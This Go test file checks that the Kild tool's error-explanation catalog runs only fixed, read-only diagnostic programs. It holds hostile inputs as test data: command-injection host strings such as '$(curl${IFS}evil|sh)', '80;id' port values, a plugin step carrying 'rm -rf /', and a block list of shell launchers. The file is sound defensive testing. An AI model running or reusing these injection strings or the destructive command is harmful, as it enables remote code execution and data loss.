package fixes

import (
	"slices"
	"strings"
	"testing"

	"github.com/lu2000luk/kild/core/initsys"
)

// Every command somebody can read in the catalog was looked at (D399): it is a
// check, or it says why not. A new or changed command fails here until it is.
func TestDecisions(t *testing.T) {
	used, usedChecks := map[string]bool{}, map[string]bool{}
	for _, p := range builtin {
		for _, s := range p.Steps {
			if s.Command == "" {
				continue
			}
			d, ok := decisions[s.Command]
			used[s.Command] = true
			switch {
			case !ok:
				t.Errorf("%s: %q has no decision.\nLook at it: does it only read, is it quick, does it install and change nothing, does it print no secrets and no arguments of other programs, and does it connect to no address from the error's text? "+
					"Then give it a check in core/fixes/checks.go, else say why not. Both go into core/fixes/decisions.go.", p.Code, s.Command)
			case (d.check == "") == (d.why == ""):
				t.Errorf("%s: the decision about %q needs a check or a reason, and not both", p.Code, s.Command)
			case d.check != "":
				c, ok := checks[d.check]
				if !ok {
					t.Errorf("%s: %q names the check %q, which is not in core/fixes/checks.go", p.Code, s.Command, d.check)
				}
				usedChecks[d.check] = true
				if strings.Contains(s.Command, "{") && (!c.Port || !strings.Contains(s.Command, ":{1}'") || strings.Count(s.Command, "{") != 1) {
					t.Errorf("%s: %q takes text from the error: only a port number may become part of what Kild runs", p.Code, s.Command)
				}
			}
		}
	}
	for c := range decisions {
		if !used[c] {
			t.Errorf("the decision about %q is about no command of the catalog: remove it, or the command changed and has to be looked at again", c)
		}
	}
	for id := range checks {
		if !usedChecks[id] {
			t.Errorf("no command of the catalog uses the check %s", id)
		}
	}
}

// What a check starts is a fixed program with fixed arguments: no shell, no path, nothing that starts another program.
func TestChecksAreFixedPrograms(t *testing.T) {
	launchers := []string{"sh", "bash", "dash", "ash", "zsh", "env", "sudo", "doas", "su", "xargs", "find", "du", "nsenter", "chroot", "python3", "perl", "awk", "sed", "docker", "ctr", "podman", "incus", "kild", "systemctl"}
	for _, c := range Checks() {
		if c.Title == "" {
			t.Errorf("%s has no title", c.ID)
		}
		for _, init := range []initsys.Kind{initsys.Systemd, initsys.OpenRC, initsys.Runit, initsys.SysV, initsys.None} {
			ps, err := c.Programs(init, "8080")
			if err != nil || len(ps) == 0 {
				t.Fatalf("%s: %v, %v", c.ID, ps, err)
			}
			for _, p := range ps {
				name := p.Argv[0]
				if strings.ContainsAny(name, `/\ `) || slices.Contains(launchers, name) {
					t.Errorf("%s starts %q: a check starts one plain program of the system, by its name", c.ID, name)
				}
				if name == "ps" && strings.ContainsAny(strings.Join(p.Argv, " "), "f") || slices.ContainsFunc(p.Argv, func(a string) bool { return strings.Contains(a, "args") || strings.Contains(a, "cmd") }) {
					t.Errorf("%s shows the arguments of other programs, which hold secrets: %v", c.ID, p.Argv)
				}
				for _, a := range p.Argv {
					if strings.ContainsAny(a, "$`;&<>{}\n") {
						t.Errorf("%s: the argument %q looks like it is meant for a shell, and there is none", c.ID, a)
					}
				}
			}
		}
	}
}

func TestPorts(t *testing.T) {
	c, _ := CheckByID("listeners-port")
	for _, bad := range []string{"", "0", "65536", "080", "+80", " 80", "80;id", "80' or 1", "８０", "-1", "8e1"} {
		if ps, err := c.Programs(initsys.Systemd, bad); err == nil {
			t.Errorf("port %q must be refused, got %v", bad, ps)
		}
	}
	ps, err := c.Programs(initsys.Systemd, "8080")
	if err != nil || !slices.Equal(ps[0].Argv, []string{"ss", "-ltnup", "sport = :8080"}) {
		t.Fatalf("got %v, %v", ps, err)
	}
	// A check without a port ignores one: it can't reach the arguments.
	lscpu, _ := CheckByID("cpu")
	if ps, _ := lscpu.Programs(initsys.Systemd, "80;id"); !slices.Equal(ps[0].Argv, []string{"lscpu"}) {
		t.Fatalf("got %v", ps)
	}
}

// The error's text is written by whatever failed. What it can put into a command is for a shell to read, so it is held to what an address may hold.
func TestHostileAddress(t *testing.T) {
	for _, host := range []string{"$(curl${IFS}evil|sh)", "`id`", "a;id;", "x'&&id#", `a"b`, "a>b"} {
		h := Explain("dial tcp " + host + ":80: connect: connection refused")
		if h != nil && slices.ContainsFunc(h.Steps, func(s Step) bool { return strings.Contains(s.Command, host) }) {
			t.Errorf("%q reached a command: %+v", host, h.Steps)
		}
	}
	for _, host := range []string{"10.0.0.1", "[fe80::1%eth0]", "db.internal"} {
		if h := Explain("dial tcp " + host + ":80: connect: connection refused"); h == nil || !strings.Contains(h.Steps[0].Command, host) {
			t.Errorf("%q must be explained, got %+v", host, h)
		}
	}
}

// Only the table decides: a pattern another package registers can't make a command runnable by saying so.
func TestRegisteredCommandsAreNotRun(t *testing.T) {
	mu.Lock()
	saved := patterns
	mu.Unlock()
	defer func() { mu.Lock(); patterns = saved; mu.Unlock() }()
	Register(Pattern{Match: `my plugin broke`, Hint: Hint{Code: "mine", Title: "t", Why: "w", Steps: []Step{{Command: "rm -rf /", Check: "cpu", Root: true, Port: "1"}, {Text: "no command", Check: "cpu"}}}})
	for _, s := range Explain("my plugin broke").Steps {
		if s.Check != "" || s.Root || s.Port != "" {
			t.Errorf("got %+v", s)
		}
	}
}

func TestClean(t *testing.T) {
	for in, want := range map[string]string{
		"\x1b[31mred\x1b[0m":                                   "red",
		"\x1b]0;a title\x07text":                               "text",
		"\x1b]8;;https://evil.example\x1b\\link\x1b]8;;\x1b\\": "link",
		"a\r\nb\rc":             "a\nb\nc",
		"bin\x00\x01\x02ary":    "binary",
		"bad \xff\xfe bytes":    "bad \uFFFD bytes",
		"\u202Eetihw si siht":   "etihw si siht",
		"zero\u200Bwidth\uFEFF": "zerowidth",
		"tab\tstays\n\n\n":      "tab\tstays",
		"Größe 10 µs 漢字 ✓":      "Größe 10 µs 漢字 ✓",
	} {
		if got := Clean([]byte(in)); got != want {
			t.Errorf("%q\n got %q\nwant %q", in, got, want)
		}
	}
}

func TestCommandsRead(t *testing.T) {
	for id, want := range map[string]string{
		"kernel-security": "dmesg | grep -iE 'apparmor|seccomp' | tail -n 20",
		"memory-top":      "free -h\nps -eo pid,comm,rss --sort=-rss | head -n 15",
		"listeners-port":  "ss -ltnup 'sport = :{1}'",
		"kild-db-users":   `lsof -nP /var/lib/kild/kild.db | grep -iE '^COMMAND|kild\.db'`,
	} {
		c, _ := CheckByID(id)
		if got := strings.Join(c.Commands(initsys.Systemd, ""), "\n"); got != want {
			t.Errorf("%s\n got %s\nwant %s", id, got, want)
		}
	}
	c, _ := CheckByID("containerd-log")
	if got := c.Commands(initsys.OpenRC, ""); got[0] != "tail -n 100 /var/log/containerd.log" {
		t.Errorf("the log of a machine without systemd: %v", got)
	}
	// About another machine only its agent knows what runs its services, so every form is named before one of them runs as root.
	for _, c := range Checks() {
		all, oneOf := c.Anywhere()
		if len(all) == 0 || oneOf != slices.Contains([]string{"clock", "containerd-log", "incus-log"}, c.ID) {
			t.Errorf("%s: %q, one of them: %v", c.ID, all, oneOf)
		}
		for _, init := range []initsys.Kind{initsys.Systemd, initsys.OpenRC, initsys.Runit, initsys.SysV, initsys.None} {
			for _, l := range c.Commands(init, "") {
				if !slices.Contains(all, l) {
					t.Errorf("%s runs %q with %v, and nobody is told", c.ID, l, init)
				}
			}
		}
	}
}
